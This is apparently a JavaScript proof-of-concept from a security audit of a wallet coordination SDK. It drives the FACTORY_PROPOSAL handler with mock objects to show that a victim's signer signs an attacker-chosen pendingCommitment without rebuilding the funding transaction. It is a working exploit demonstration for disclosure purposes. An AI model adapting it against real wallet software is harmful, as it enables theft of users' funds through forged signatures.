// Read-only PoC: the RFC-035 wallet coordination handler for FACTORY_PROPOSAL
// signs a peer-supplied pendingCommitment without rebuilding the funding tx.
// (CAN-018 was fixed in the *host* path only.)
const path = '/Users/peter.cheek/Downloads/CRYSTAL_LABS/TOTEM/totem-sdk/packages/omnia-factory/dist/cjs';
const { createFactoryCoordination } = require(path + '/coordination.js');

const VICTIM = '0x' + 'b'.repeat(64);
const ATTACKER = '0x' + 'a'.repeat(64);
let signedDigest = null;

const signer = {
  publicKeyDigest: VICTIM,
  async sign(digest) { signedDigest = Buffer.from(digest).toString('hex'); return new Uint8Array([1, 2, 3]); },
};
let n = 0;
const leaseProvider = {
  async reserveKeyUse() { return { reservationId: 'r' + (++n), indices: { addressIndex: 0, l1: 0, l2: n } }; },
  async burnReservation() {},
  async commitKeyUse() {},
};

const coordination = createFactoryCoordination({
  factories: new Map(),
  bundle: { signer, leaseProvider, verify: () => true },
  ttlMs: 60000,
});

const attackerCommitment = 'f'.repeat(64); // attacker-chosen 32 bytes
const factory = {
  factoryId: 'attacker-factory',
  participants: [
    { partyId: 'attacker', publicKeyDigest: ATTACKER },
    { partyId: 'victim', publicKeyDigest: VICTIM },
  ],
  totalValue: 1n, tokenId: '0x00', tokenScale: 0,
  allocations: { attacker: 1n, victim: 0n },
  virtualChannels: [], currentSequence: 0, status: 'opening',
  stateLog: [], fundingScript: 'RETURN TRUE', fundingAddress: '0x00',
  pendingCommitment: attackerCommitment,
  pendingSignatures: {},
};

const sent = [];
const ctx = {
  peer: { pubkey: ATTACKER },
  from: ATTACKER,
  message: { type: 'FACTORY_PROPOSAL', channelId: 'attacker-factory', nonce: 1, payload: factory },
  correlationId: 'attacker-factory',
  store: { async getProposal() { return null; }, async putProposal() {}, async setProposalState() {}, async recordAcceptance() { return true; }, async listAcceptances() { return []; }, async deleteProposal() { return true; } },
  policy: { autoAccept: true, ttlMs: 60000 },
  send: async (type, payload) => { sent.push({ type, payload }); },
  sendTo: async () => {},
};

(async () => {
  await coordination.handlers.FACTORY_PROPOSAL(ctx);
  console.log('handler returned without rebuilding the funding tx');
  console.log('victim signed commitment === attacker-chosen:', signedDigest === attackerCommitment);
  console.log('replied:', sent.map(s => s.type).join(','));
})().catch(e => { console.error('REJECTED:', e.message); process.exit(2); });
